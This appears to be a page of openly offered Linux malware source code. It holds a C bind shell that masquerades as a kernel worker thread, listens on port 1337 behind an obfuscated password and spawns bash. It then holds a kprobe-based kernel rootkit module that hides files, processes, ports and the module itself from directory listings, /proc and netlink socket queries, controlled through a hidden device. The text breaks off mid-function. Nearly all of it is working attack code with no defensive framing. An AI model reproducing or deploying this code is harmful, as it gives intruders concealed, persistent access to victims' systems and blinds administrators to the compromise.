
# Linux Rootkit
## Bind Shell
```c++
#include <arpa/inet.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <pty.h>
#include <signal.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>
#include <errno.h>

#define MASQ  "kworker/u8:1"
#define MASQ2 "[kworker/u8:1]"

static const unsigned char PW[] = {0x2f, 0x34, 0x33, 0x22, 0x1a, 0x28, 0x6a, 0x6a, 0x2e};
#define PWKEY 0x5a
#define PWLEN (sizeof PW)

static int pw_ok(const char *in) {
    int diff = 0;
    for (size_t i = 0; i < PWLEN; i++) {
        unsigned char c = (unsigned char)in[i];
        diff |= (int)(c ^ PW[i] ^ PWKEY);
    }
    return diff == 0 && in[PWLEN] == 0;
}

/* read one line, 20s timeout, strips CRLF */
static int read_line(int s, char *out, size_t cap) {
    size_t i = 0;
    out[0] = 0;
    for (;;) {
        struct pollfd pf = {s, POLLIN, 0};
        if (poll(&pf, 1, 20000) <= 0) return 0;
        ssize_t n = recv(s, out + i, cap - 1 - i, 0);
        if (n <= 0) return 0;
        size_t start = i;
        i += (size_t)n;
        out[i] = 0;
        char *nl = (char *)memchr(out + start, '\n', (size_t)n);
        if (nl) {
            if (nl > out && nl[-1] == '\r') nl[-1] = 0;
            *nl = 0;
            return 1;
        }
        if (i >= cap - 1) return 1;
    }
}

static int auth(int s) {
    static const char prompt[] = "Password: ";
    for (int t = 0; t < 3; t++) {
        if (write(s, prompt, sizeof prompt - 1) <= 0) return 0;
        char pw[64];
        if (!read_line(s, pw, sizeof pw)) return 0;
        if (pw_ok(pw)) {
            write(s, "\n", 1);
            return 1;
        }
        struct timespec ts = {1, 0};
        nanosleep(&ts, nullptr);
        if (write(s, "Authentication failure\n", 23) <= 0) return 0;
    }
    return 0;
}

static void handle(int s) {
    prctl(PR_SET_NAME, MASQ, 0, 0, 0);
    if (!auth(s)) { close(s); return; }

    int master;
    struct winsize ws = {24, 80, 0, 0};
    pid_t pid = forkpty(&master, nullptr, nullptr, &ws);
    if (pid < 0) { close(s); return; }
    if (pid == 0) {
        signal(SIGCHLD, SIG_DFL);
        prctl(PR_SET_NAME, "-bash", 0, 0, 0);
        setenv("TERM", "xterm-256color", 1);
        setenv("PS1", "\\[\\e[32m\\]\\u@\\h\\[\\e[0m\\]:\\w\\$ ", 1);
        execl("/bin/bash", "-bash", "-i", (char *)nullptr);
        _exit(1);
    }

    struct pollfd p[2] = {{s, POLLIN, 0}, {master, POLLIN, 0}};
    char buf[8192];
    for (;;) {
        if (poll(p, 2, -1) < 0) { if (errno == EINTR) continue; break; }
        for (int i = 0; i < 2; i++) {
            if (!(p[i].revents & (POLLIN | POLLHUP | POLLERR))) continue;
            ssize_t n = read(p[i].fd, buf, sizeof buf);
            if (n <= 0) goto done;
            int out = p[1 - i].fd;
            for (ssize_t off = 0; off < n;) {
                ssize_t w = write(out, buf + off, n - off);
                if (w <= 0) { if (errno == EINTR) continue; goto done; }
                off += w;
            }
        }
    }
done:
    close(master);
    close(s);
    kill(pid, SIGKILL);
    waitpid(pid, nullptr, 0);
}

int main(int argc, char **argv) {
    prctl(PR_SET_NAME, MASQ, 0, 0, 0);
    if (argv && argv[0]) {
        size_t cap = strlen(argv[0]);
        if (cap >= sizeof(MASQ2) - 1) {
            memset(argv[0], 0, cap);
            memcpy(argv[0], MASQ2, sizeof(MASQ2) - 1);
        }
    }
    signal(SIGPIPE, SIG_IGN);
    signal(SIGCHLD, SIG_IGN);

    int one = 1;
    int l = socket(AF_INET, SOCK_STREAM, 0);
    if (l < 0) return 1;
    setsockopt(l, SOL_SOCKET, SO_REUSEADDR, &one, sizeof one);

    struct sockaddr_in a;
    memset(&a, 0, sizeof a);
    a.sin_family = AF_INET;
    a.sin_port = htons(1337);
    a.sin_addr.s_addr = INADDR_ANY;
    if (bind(l, (struct sockaddr *)&a, sizeof a) < 0) return 0; /* already up: exit 0, no restart storm */
    if (listen(l, 8) < 0) return 1;

    for (;;) {
        int s = accept(l, nullptr, nullptr);
        if (s < 0) continue;
        setsockopt(s, IPPROTO_TCP, TCP_NODELAY, &one, sizeof one);
        if (fork() == 0) {
            close(l);
            signal(SIGCHLD, SIG_DFL);                                                        handle(s);
            _exit(0);
        }
        close(s);
    }
}
```
## Kernel Rootkit AMD Architecture Debian Based
- Directory Hide
- Process Hide
- Port Hide
- Self Hide

**Kernel Rootkit Source Code**
```c
// SPDX-License-Identifier: GPL-2.0
/* rootkit - kernel-side visibility filter with runtime control (/dev/.auxctl) */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/uaccess.h>
#include <linux/uio.h>
#include <linux/slab.h>
#include <linux/file.h>
#include <linux/fs.h>
#include <linux/dcache.h>
#include <linux/magic.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/sched/task.h>
#include <linux/pid.h>
#include <linux/net.h>
#include <linux/netlink.h>
#include <linux/sock_diag.h>
#include <linux/inet_diag.h>
#include <linux/string.h>
#include <linux/miscdevice.h>
#include <linux/spinlock.h>
#include <linux/tty.h>
#include <linux/tty_flip.h>
#include <linux/termios.h>
#include <linux/cred.h>
#include <linux/jiffies.h>
#include <linux/workqueue.h>
#include <linux/fs_struct.h>
#include <linux/path.h>

#define MASK            "kworker/u8:1"
#define HIDDEN_DIR      ".dbus-1"
#define CTL_NAME        ".auxctl"
#define MAXBUF          (64 * 1024)
#define MAX_NAMES       48
#define MAX_PORTS       64
#define MAX_COMMS       32
#define NAME_LEN        128

struct ld64 {
        u64 d_ino;
        s64 d_off;
        u16 d_reclen;
        u8  d_type;
        char d_name[];
};

typedef struct task_struct *(*ftbv_t)(pid_t);
static ftbv_t ftbv;

/* ================= rule table ================= */
struct nrule { char name[NAME_LEN]; u8 prot; };

static struct nrule     nr[MAX_NAMES];  static int n_nr;
static u16              pr[MAX_PORTS];  static u8 pr_prot[MAX_PORTS]; static int n_pr;
static char             cr[MAX_COMMS][TASK_COMM_LEN]; static int n_cr;

static DEFINE_SPINLOCK(rtab);
static char last_msg[160];
static int msg_pending;

static int any_rules(void)
{
        return n_nr || n_pr || n_cr;
}

static int name_eq(const char *a, const char *b)
{
        return !strcmp(a, b);
}

static int port_hidden(u16 p)
{
        unsigned long f;
        int i, r = 0;

        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_pr; i++)
                if (pr[i] == p) {
                        r = 1;
                        break;
                }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int comm_hidden(const char *c)
{
        unsigned long f;
        int i, r = 0;

        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_cr; i++)
                if (!strcmp(cr[i], c)) {
                        r = 1;
                        break;
                }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

/* absolute path of the open directory (pointer into buf), or NULL */
static const char *file_dirpath(struct file *file, char *buf, size_t cap)
{
        char *p;

        if (!file)
                return NULL;
        p = d_path(&file->f_path, buf, (int)cap);
        if (IS_ERR(p))
                return NULL;
        return p;
}

static int join_path(char *out, size_t cap, const char *dirp, const char *nm)
{
        size_t dl = strlen(dirp);
        int need_slash = (dl == 0 || dirp[dl - 1] != '/');
        int n = snprintf(out, cap, "%s%s%s", dirp, need_slash ? "/" : "", nm);

        return n >= 0 && (size_t)n < cap;
}

/* does this directory entry match a (path or basename) rule? */
static int entry_hidden(const char *dirp, const char *nm)
{
        unsigned long f;
        char full[300];
        int have_full = dirp && join_path(full, sizeof full, dirp, nm);
        int i, r = 0;

        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_nr; i++) {
                const char *rule = nr[i].name;

                if (!strchr(rule, '/')) {
                        if (name_eq(rule, nm)) {
                                r = 1;
                                break;
                        }
                } else if (have_full && name_eq(rule, full)) {
                        r = 1;
                        break;
                }
        }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

/* is this directory itself hidden (=> hide all of its contents)? */
static int dir_hidden(const char *dirp)
{
        unsigned long f;
        const char *base;
        int i, r = 0;

        if (!dirp)
                return 0;
        base = strrchr(dirp, '/');
        base = base ? base + 1 : dirp;
        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_nr; i++) {
                const char *rule = nr[i].name;

                if (!strchr(rule, '/')) {
                        if (name_eq(rule, base)) {
                                r = 1;
                                break;
                        }
                } else if (name_eq(rule, dirp)) {
                        r = 1;
                        break;
                }
        }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

/* ================= task matching ================= */
static int task_hidden(struct task_struct *t)
{
        struct task_struct *p = t;
        int i;

        for (i = 0; i < 8 && p; i++) {
                if (p->comm[0]) {
                        if (!strncmp(p->comm, MASK, sizeof(MASK) - 1))
                                return 1;
                        if (comm_hidden(p->comm))
                                return 1;
                }
                p = p->real_parent;
        }
        return 0;
}

static int proc_pid_hidden(unsigned long v)
{
        struct task_struct *t;
        int r = 0;

        if (!ftbv)
                return 0;
        rcu_read_lock();
        t = ftbv((pid_t)v);
        if (t && task_hidden(t))
                r = 1;
        rcu_read_unlock();
        return r;
}

/* ================= getdents64 ================= */
struct gdctx { int fd; unsigned long ubuf; };

static int gd_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct gdctx *c = (struct gdctx *)ri->data;
        struct pt_regs *r = (struct pt_regs *)regs->di;

        c->fd = (int)r->di;
        c->ubuf = r->si;
        return 0;
}

static int gd_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct gdctx *c = (struct gdctx *)ri->data;
        long ret = (long)regs->ax;
        struct fd f;
        struct dentry *d = NULL;
        char pbuf[512];
        const char *dirp = NULL;
        int is_proc = 0, hide_all = 0;
        struct ld64 *b;
        unsigned long len, off = 0, out = 0;

        if (ret <= 0 || !any_rules())
                return 0;
        len = (unsigned long)ret;
        if (len > MAXBUF)
                return 0;

        f = fdget(c->fd);
        if (f.file) {
                d = f.file->f_path.dentry;
                if (d && d->d_sb) {
                        if (d == d->d_sb->s_root && d->d_sb->s_magic == PROC_SUPER_MAGIC)
                                is_proc = 1;
                        dirp = file_dirpath(f.file, pbuf, sizeof pbuf);
                        hide_all = dir_hidden(dirp);
                }
                fdput(f);
        }
        if (!d)
                return 0;

        b = kmalloc(len, GFP_ATOMIC);
        if (!b)
                return 0;
        if (copy_from_user(b, (void __user *)c->ubuf, len)) {
                kfree(b);
                return 0;
        }

        while (off + offsetof(struct ld64, d_name) + 2 <= len) {
                struct ld64 *e = (struct ld64 *)((char *)b + off);
                unsigned int rl = e->d_reclen, nl;
                char nm[NAME_LEN];
                int drop = hide_all;

                if (rl < offsetof(struct ld64, d_name) + 2 || off + rl > len)
                        break;
                nl = rl - offsetof(struct ld64, d_name);
                if (nl >= sizeof(nm))
                        nl = sizeof(nm) - 1;
                memcpy(nm, e->d_name, nl);
                nm[nl] = 0;

                if (!drop)
                        drop = entry_hidden(dirp, nm);
                if (!drop && is_proc) {
                        unsigned long v = 0;
                        int i = 0, digits = 1;

                        if (nm[0] >= '0' && nm[0] <= '9') {
                                while (nm[i] >= '0' && nm[i] <= '9') {
                                        v = v * 10 + (unsigned long)(nm[i] - '0');
                                        if (++i > 9) {
                                                digits = 0;
                                                break;
                                        }
                                }
                                if (digits && !nm[i] && proc_pid_hidden(v))
                                        drop = 1;
                        }
                }
                if (!drop) {
                        if (out != off)
                                memmove((char *)b + out, e, rl);
                        out += rl;
                }
                off += rl;
        }

        if (out != len) {
                if (out && copy_to_user((void __user *)c->ubuf, b, out)) {
                        kfree(b);
                        return 0;
                }
                regs->ax = (long)out;
        }
        kfree(b);
        return 0;
}

/* ================= /proc text filtering ================= */
static int hex4(const char *q, const char *end)
{
        unsigned int v = 0;
        int i;

        if (end - q < 4)
                return -1;
        for (i = 0; i < 4; i++) {
                char c = q[i];

                if (c >= '0' && c <= '9')
                        v = v * 16 + (unsigned int)(c - '0');
                else if (c >= 'A' && c <= 'F')
                        v = v * 16 + (unsigned int)(c - 'A' + 10);
                else if (c >= 'a' && c <= 'f')
                        v = v * 16 + (unsigned int)(c - 'a' + 10);
                else
                        return -1;
        }
        return (int)v;
}

static int tcp_line_hidden(const char *l, unsigned long n)
{
        const char *end = l + n;
        const char *c1, *c2, *c3;
        int p;

        c1 = memchr(l, ':', n);
        if (!c1)
                return 0;
        c2 = memchr(c1 + 1, ':', (size_t)(end - c1 - 1));
        if (!c2)
                return 0;
        c3 = memchr(c2 + 1, ':', (size_t)(end - c2 - 1));
        p = hex4(c2 + 1, end);
        if (p >= 0 && port_hidden((u16)p))
                return 1;
        if (c3) {
                p = hex4(c3 + 1, end);
                if (p >= 0 && port_hidden((u16)p))
                        return 1;
        }
        return 0;
}

static int proc_kind(struct file *file)
{
        struct dentry *d;

        if (!file)
                return 0;
        d = file->f_path.dentry;
        if (!d || !d->d_sb || d->d_sb->s_magic != PROC_SUPER_MAGIC)
                return 0;
        if (!strcmp(d->d_name.name, "tcp") || !strcmp(d->d_name.name, "tcp6") ||
            !strcmp(d->d_name.name, "udp") || !strcmp(d->d_name.name, "udp6"))
                return 1;
        if (!strcmp(d->d_name.name, "modules"))
                return 2;
        return 0;
}

static void filter_text(void __user *ub, unsigned long len, int kind,
                        struct pt_regs *regs)
{
        char *b;
        unsigned long off = 0, out = 0;

        b = kmalloc(len, GFP_ATOMIC);
        if (!b)
                return;
        if (copy_from_user(b, ub, len)) {
                kfree(b);
                return;
        }
        while (off < len) {
                char *nl = memchr(b + off, '\n', len - off);
                unsigned long ll = (nl ? (unsigned long)(nl - (b + off)) + 1
                                       : len - off);
                int drop;

                if (kind == 1) {
                        drop = tcp_line_hidden(b + off, ll);
                } else {
                        unsigned long f;
                        int i;

                        drop = 0;
                        spin_lock_irqsave(&rtab, f);
                        for (i = 0; i < n_nr; i++)
                                if (nr[i].prot && !strchr(nr[i].name, '/') &&
                                    ll > strlen(nr[i].name) &&
                                    !strncmp(b + off, nr[i].name, strlen(nr[i].name)) &&
                                    (b + off)[strlen(nr[i].name)] == ' ') {
                                        drop = 1;
                                        break;
                                }
                        spin_unlock_irqrestore(&rtab, f);
                }
                if (!drop) {
                        if (out != off)
                                memmove(b + out, b + off, ll);
                        out += ll;
                }
                off += ll;
                if (!nl)
                        break;
        }
        if (out != len) {
                if (out && copy_to_user(ub, b, out)) {
                        kfree(b);
                        return;
                }
                regs->ax = (long)out;
        }
        kfree(b);
}

struct srctx { struct file *file; unsigned long ubuf; };

static int sr_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct srctx *c = (struct srctx *)ri->data;

        c->file = (struct file *)regs->di;
        c->ubuf = regs->si;
        return 0;
}

static int sr_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct srctx *c = (struct srctx *)ri->data;
        long ret = (long)regs->ax;
        int kind;

        if (ret <= 0 || (unsigned long)ret > MAXBUF)
                return 0;
        kind = proc_kind(c->file);
        if (!kind)
                return 0;
        filter_text((void __user *)c->ubuf, (unsigned long)ret, kind, regs);
        return 0;
}

struct sictx { struct file *file; unsigned long ubuf; };

static int si_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct sictx *c = (struct sictx *)ri->data;
        struct kiocb *iocb = (struct kiocb *)regs->di;
        struct iov_iter *it = (struct iov_iter *)regs->si;

        c->file = (iocb && iocb->ki_filp) ? iocb->ki_filp : NULL;
        c->ubuf = (it && iter_is_iovec(it)) ? (unsigned long)it->iov->iov_base : 0;
        return 0;
}

static int si_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct sictx *c = (struct sictx *)ri->data;
        long ret = (long)regs->ax;
        int kind;

        if (ret <= 0 || !c->ubuf || (unsigned long)ret > MAXBUF)
                return 0;
        kind = proc_kind(c->file);
        if (!kind)
                return 0;
        filter_text((void __user *)c->ubuf, (unsigned long)ret, kind, regs);
        return 0;
}

/* ================= netlink sock_diag ================= */
struct nlctx { struct socket *sock; struct msghdr *msg; };

static int nl_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct nlctx *c = (struct nlctx *)ri->data;

        c->sock = (struct socket *)regs->di;
        c->msg = (struct msghdr *)regs->si;
        return 0;
}

static int nl_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct nlctx *c = (struct nlctx *)ri->data;
        long ret = (long)regs->ax;
        struct nlmsghdr *nh;
        unsigned long len, off = 0, out = 0;
        char *b;
        void __user *ub;

        if (ret <= 0 || !c->sock || !c->sock->sk || !c->msg || !n_pr)
                return 0;
        if (c->sock->sk->sk_family != AF_NETLINK ||
            c->sock->sk->sk_protocol != NETLINK_SOCK_DIAG)
                return 0;
        if (!iter_is_iovec(&c->msg->msg_iter))
                return 0;
        ub = c->msg->msg_iter.iov[0].iov_base;
        if (!ub)
                return 0;
        len = (unsigned long)ret;
        if (len > MAXBUF)
                return 0;

        b = kmalloc(len, GFP_ATOMIC);
        if (!b)
                return 0;
        if (copy_from_user(b, ub, len)) {
                kfree(b);
                return 0;
        }
        while (off + NLMSG_HDRLEN <= len) {
                int drop = 0;
                unsigned long mlen;

                nh = (struct nlmsghdr *)(b + off);
                mlen = nh->nlmsg_len;
                if (mlen < NLMSG_HDRLEN || off + mlen > len)
                        break;
                if (nh->nlmsg_type == SOCK_DIAG_BY_FAMILY &&
                    mlen >= NLMSG_LENGTH(sizeof(struct inet_diag_msg))) {
                        struct inet_diag_msg *m = NLMSG_DATA(nh);

                        if (port_hidden(ntohs(m->id.idiag_sport)) ||
                            port_hidden(ntohs(m->id.idiag_dport)))
                                drop = 1;
                }
                if (!drop) {
                        if (out != off)
                                memmove(b + out, b + off, mlen);
                        out += mlen;
                }
                off += NLMSG_ALIGN(mlen);
        }
        if (out != len) {
                if (out && copy_to_user(ub, b, out)) {
                        kfree(b);
                        return 0;
                }
                regs->ax = (long)out;
        }
        kfree(b);
        return 0;
}

/* ================= control device ================= */
static void set_msg(const char *s)
{
        unsigned long f;

        spin_lock_irqsave(&rtab, f);
        strncpy(last_msg, s, sizeof(last_msg) - 1);
        last_msg[sizeof(last_msg) - 1] = 0;
        msg_pending = 1;
        spin_unlock_irqrestore(&rtab, f);
}

static void trim_trailing_slash(char *s)
{
        size_t l = strlen(s);

        while (l > 1 && s[l - 1] == '/')
                s[--l] = 0;
}

static int add_name(const char *s, int prot)
{
        unsigned long f;
        char t[NAME_LEN];
        int i, r = -1;

        strncpy(t, s, NAME_LEN - 1);
        t[NAME_LEN - 1] = 0;
        trim_trailing_slash(t);
        if (!t[0])
                return -1;
        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_nr; i++)
                if (!strcmp(nr[i].name, t)) {
                        r = 0;
                        goto out;
                }
        if (n_nr >= MAX_NAMES)
                goto out;
        strncpy(nr[n_nr].name, t, NAME_LEN - 1);
        nr[n_nr].name[NAME_LEN - 1] = 0;
        nr[n_nr].prot = (u8)prot;
        n_nr++;
        r = 0;
out:
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int del_name(const char *s)
{
        unsigned long f;
        char t[NAME_LEN];
        int i, r = -1;

        strncpy(t, s, NAME_LEN - 1);
        t[NAME_LEN - 1] = 0;
        trim_trailing_slash(t);
        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_nr; i++)
                if (!strcmp(nr[i].name, t) && !nr[i].prot) {
                        nr[i] = nr[n_nr - 1];
                        n_nr--;
                        r = 0;
                        break;
                }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int add_port(unsigned int p, int prot)
{
        unsigned long f;
        int i, r = -1;

        if (!p || p > 65535)
                return -1;
        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_pr; i++)
                if (pr[i] == (u16)p) {
                        r = 0;
                        goto out;
                }
        if (n_pr >= MAX_PORTS)
                goto out;
        pr[n_pr] = (u16)p;
        pr_prot[n_pr] = (u8)prot;
        n_pr++;
        r = 0;
out:
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int del_port(unsigned int p)
{
        unsigned long f;
        int i, r = -1;

        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_pr; i++)
                if (pr[i] == (u16)p && !pr_prot[i]) {
                        pr[i] = pr[n_pr - 1];
                        pr_prot[i] = pr_prot[n_pr - 1];
                        n_pr--;
                        r = 0;
                        break;
                }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int add_comm(const char *s)
{
        unsigned long f;
        int i, r = -1;

        if (!s[0])
                return -1;
        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_cr; i++)
                if (!strcmp(cr[i], s)) {
                        r = 0;
                        goto out;
                }
        if (n_cr >= MAX_COMMS)
                goto out;
        strncpy(cr[n_cr], s, TASK_COMM_LEN - 1);
        cr[n_cr][TASK_COMM_LEN - 1] = 0;
        n_cr++;
        r = 0;
out:
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static int del_comm(const char *s)
{
        unsigned long f;
        int i, r = -1;

        spin_lock_irqsave(&rtab, f);
        for (i = 0; i < n_cr; i++)
                if (!strcmp(cr[i], s)) {
                        strncpy(cr[i], cr[n_cr - 1], TASK_COMM_LEN);
                        n_cr--;
                        r = 0;
                        break;
                }
        spin_unlock_irqrestore(&rtab, f);
        return r;
}

static void do_cmd(char *line)
{
        char line2[256];
        char *tok[4];
        int n = 0, i;
        char *p;
        unsigned int v;
        char msg[160];

        msg[0] = 0;
        /* terse form: "-port 8000" => "hide -port 8000"; "+f /x" => "unhide -f /x" */
        if ((line[0] == '-' || line[0] == '+') && line[1]) {
                snprintf(line2, sizeof line2, "%s -%s",
                         line[0] == '-' ? "hide" : "unhide", line + 1);
                line = line2;
        }
        p = line;
        while (n < 4) {
                while (*p == ' ' || *p == '\t')
                        p++;
                if (!*p)
                        break;
                tok[n++] = p;
                while (*p && *p != ' ' && *p != '\t')
                        p++;
                if (*p)
                        *p++ = 0;
        }
        if (!n)
                return;

        if (!strcmp(tok[0], "clear")) {
                unsigned long f;
                int k = 0;

                spin_lock_irqsave(&rtab, f);
                for (i = 0; i < n_nr; i++)
                        if (nr[i].prot)
                                nr[k++] = nr[i];
                n_nr = k;
                k = 0;
                for (i = 0; i < n_pr; i++)
                        if (pr_prot[i]) {
                                pr[k] = pr[i];
                                pr_prot[k] = pr_prot[i];
                                k++;
                        }
                n_pr = k;
                n_cr = 0;
                spin_unlock_irqrestore(&rtab, f);
                set_msg("ok: cleared");
                return;
        }

        if (n < 3) {
                set_msg("err: use -f <name|path> | -port <n> | -c <comm>; +flag to unhide; clear");
                return;
        }

        v = 0;
        if (!strcmp(tok[1], "-port")) {
                if (kstrtouint(tok[2], 10, &v)) {
                        set_msg("err: bad number");
                        return;
                }
        }

        if (!strcmp(tok[0], "hide")) {
                if (!strcmp(tok[1], "-f")) {
                        if (add_name(tok[2], 0))
                                set_msg("err: name table full");
                        else
                                snprintf(msg, sizeof msg, "ok: hidden name %s", tok[2]);
                } else if (!strcmp(tok[1], "-port")) {
                        if (add_port(v, 0))
                                set_msg("err: bad port / table full");
                        else
                                snprintf(msg, sizeof msg, "ok: hidden port %u", v);
                } else if (!strcmp(tok[1], "-c")) {
                        if (add_comm(tok[2]))
                                set_msg("err: comm table full");
                        else
                                snprintf(msg, sizeof msg, "ok: hidden comm %s", tok[2]);
                } else {
                        set_msg("err: unknown flag");
                        return;
                }
                if (msg[0])
                        set_msg(msg);
                return;
        }

        if (!strcmp(tok[0], "unhide")) {
                if (!strcmp(tok[1], "-f")) {
                        if (del_name(tok[2]))
                                set_msg("err: no such rule (or protected)");
                        else
                                snprintf(msg, sizeof msg, "ok: visible name %s", tok[2]);
                } else if (!strcmp(tok[1], "-port")) {
                        if (del_port(v))
                                set_msg("err: no such port rule (or protected)");
                        else
                                snprintf(msg, sizeof msg, "ok: visible port %u", v);
                } else if (!strcmp(tok[1], "-c")) {
                        if (del_comm(tok[2]))
                                set_msg("err: no such comm rule");
                        else
                                snprintf(msg, sizeof msg, "ok: visible comm %s", tok[2]);
                } else {
                        set_msg("err: unknown flag");
                        return;
                }
                if (msg[0])
                        set_msg(msg);
                return;
        }

        set_msg("err: unknown command");
}

static ssize_t ctl_write(struct file *fp, const char __user *ub, size_t n,
                         loff_t *pp)
{
        char buf[256];
        size_t orig = n;
        size_t len;

        if (n >= sizeof(buf))
                n = sizeof(buf) - 1;
        if (copy_from_user(buf, ub, n))
                return -EFAULT;
        buf[n] = 0;
        len = n;
        while (len && (buf[len - 1] == '\n' || buf[len - 1] == '\r' ||
                       buf[len - 1] == ' ' || buf[len - 1] == '\t'))
                buf[--len] = 0;
        if (len)
                do_cmd(buf);
        return (ssize_t)orig;
}

static ssize_t ctl_read(struct file *fp, char __user *ub, size_t n, loff_t *pp)
{
        char *buf;
        int len = 0, i;
        unsigned long f;

        if (*pp)
                return 0;
        buf = kmalloc(4096, GFP_KERNEL);
        if (!buf)
                return -ENOMEM;

        spin_lock_irqsave(&rtab, f);
        if (msg_pending) {
                len += scnprintf(buf + len, 4096 - len, "%s\n", last_msg);
                msg_pending = 0;
        }
        len += scnprintf(buf + len, 4096 - len, "names=%d ports=%d comms=%d\n",
                         n_nr, n_pr, n_cr);
        for (i = 0; i < n_nr; i++)
                len += scnprintf(buf + len, 4096 - len, "f    %s%s\n",
                                 nr[i].name, nr[i].prot ? "  (builtin)" : "");
        for (i = 0; i < n_pr; i++)
                len += scnprintf(buf + len, 4096 - len, "port %u%s\n",
                                 pr[i], pr_prot[i] ? "  (builtin)" : "");
        for (i = 0; i < n_cr; i++)
                len += scnprintf(buf + len, 4096 - len, "comm %s\n", cr[i]);
        spin_unlock_irqrestore(&rtab, f);

        if (len > (int)n)
                len = (int)n;
        if (copy_to_user(ub, buf, len)) {
                kfree(buf);
                return -EFAULT;
        }
        *pp += len;
        kfree(buf);
        return len;
}

static const struct file_operations ctl_fops = {
        .owner          = THIS_MODULE,
        .read           = ctl_read,
        .write          = ctl_write,
        .llseek         = noop_llseek,
};

static struct miscdevice ctl_dev = {
        .minor  = MISC_DYNAMIC_MINOR,
        .name   = CTL_NAME,
        .fops   = &ctl_fops,
        .mode   = 0600,
};

/* ================= console command detector (n_tty_read) ================= */
#define CSZ             256
#define CTTY_MAX        8
#define CMD_DELAY_MS    70
#define COUT_SZ         1536

struct cst {
        struct tty_struct *tty;
        char buf[CSZ];
        unsigned int len;
        unsigned long last;
        u8 esc;
};

static struct cst cst_tab[CTTY_MAX];
static DEFINE_SPINLOCK(cst_lock);

static char cq_line[CSZ];
static struct tty_struct *cq_tty;
static struct path cq_pwd;
static int cq_have_pwd;
static int cq_hist_ok;
static int cq_ready;
static DEFINE_SPINLOCK(cq_lock);
static char cq_out[COUT_SZ];

static void console_work_fn(struct work_struct *w);
static DECLARE_DELAYED_WORK(console_work, console_work_fn);

static int is_shell(void)
{
        static const char *const nm[] = {
                "bash", "sh", "dash", "zsh", "ksh", "ash", "fish",
                "busybox", NULL
        };
        int i;

        for (i = 0; nm[i]; i++)
                if (!strcmp(current->comm, nm[i]))
                        return 1;
        return 0;
}

static int hist_capable(const char *c)
{
        return !strcmp(c, "bash");
}

static int looks_cmd(const char *b, unsigned int len)
{
        unsigned int i = 0;

        while (i < len && (b[i] == ' ' || b[i] == '\t'))
                i++;
        if (len - i >= 4 && !strncmp(b + i, "hide", 4) &&
            (i + 4 == len || b[i + 4] == ' ' || b[i + 4] == '\t'))
                return 1;
        if (len - i >= 6 && !strncmp(b + i, "unhide", 6) &&
            (i + 6 == len || b[i + 6] == ' ' || b[i + 6] == '\t'))
                return 1;
        return 0;
}

struct nrctx { struct tty_struct *tty; unsigned char *buf; size_t nr; };

static int nr_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
        struct nrctx *c = (struct nrctx *)ri->data;

        c->tty = (struct tty_struct *)regs->di;
        c->buf = (unsigned char *)regs->dx;
        c->nr = (size_t)regs->cx;
        return 0;
}

static void norm_abs(char *p)
{
        char out[600];
        char *seg, *next;
        size_t ol;

        out[0] = 0;
        seg = p;
        while (*seg) {
                while (*seg == '/')
                        seg++;
                if (!*seg)
                        break;
                next = strchr(seg, '/');
                if (next)
                        *next = 0;
                if (!strcmp(seg, ".")) {
                        /* skip */
                } else if (!strcmp(seg, "..")) {
                        char *sl = strrchr(out, '/');

                        if (sl)
                                *sl = 0;
                        else
                                out[0] = 0;
                } else {
                        ol = strlen(out);
                        snprintf(out + ol, sizeof out - ol, "/%s", seg);
                }
                if (!next)
                        break;
                seg = next + 1;
        }
        strncpy(p, out[0] ? out : "/", 511);
        p[511] = 0;
}

static int console_parse(char *line, const char *cwd, char *out, size_t cap)
{
        char *tok[4], *p, *flag, *arg;
        char target[512];
        int n = 0, unhide;

        p = line;
        while (n < 4) {
                while (*p == ' ' || *p == '\t')
                        p++;
                if (!*p)
                        break;
                tok[n++] = p;
                while (*p && *p != ' ' && *p != '\t')
                        p++;
                if (*p)
                        *p++ = 0;
        }
        if (!n)
                return 0;
        if (!strcmp(tok[0], "hide"))
                unhide = 0;
        else if (!strcmp(tok[0], "unhide"))
                unhide = 1;
        else
                return 0;

        if (n == 1)
                return 2;
        if (!strcmp(tok[1], "list") || !strcmp(tok[1], "show") ||
            !strcmp(tok[1], "status"))
                return 2;
        if (!strcmp(tok[1], "clear") && n == 2)
                return 3;
        if (!strcmp(tok[1], "help") || !strcmp(tok[1], "?"))
                return 5;
        if (!strcmp(tok[1], "shell") && n == 2)
                return unhide ? 7 : 6;

        if (!strcmp(tok[1], "-f") || !strcmp(tok[1], "-port") ||
            !strcmp(tok[1], "-c")) {
                if (n < 3)
                        return 5;
                flag = tok[1] + 1;
                arg = tok[2];
        } else if (!strcmp(tok[1], "file") || !strcmp(tok[1], "path")) {
                if (n < 3)
                        return 5;
                flag = "f";
                arg = tok[2];
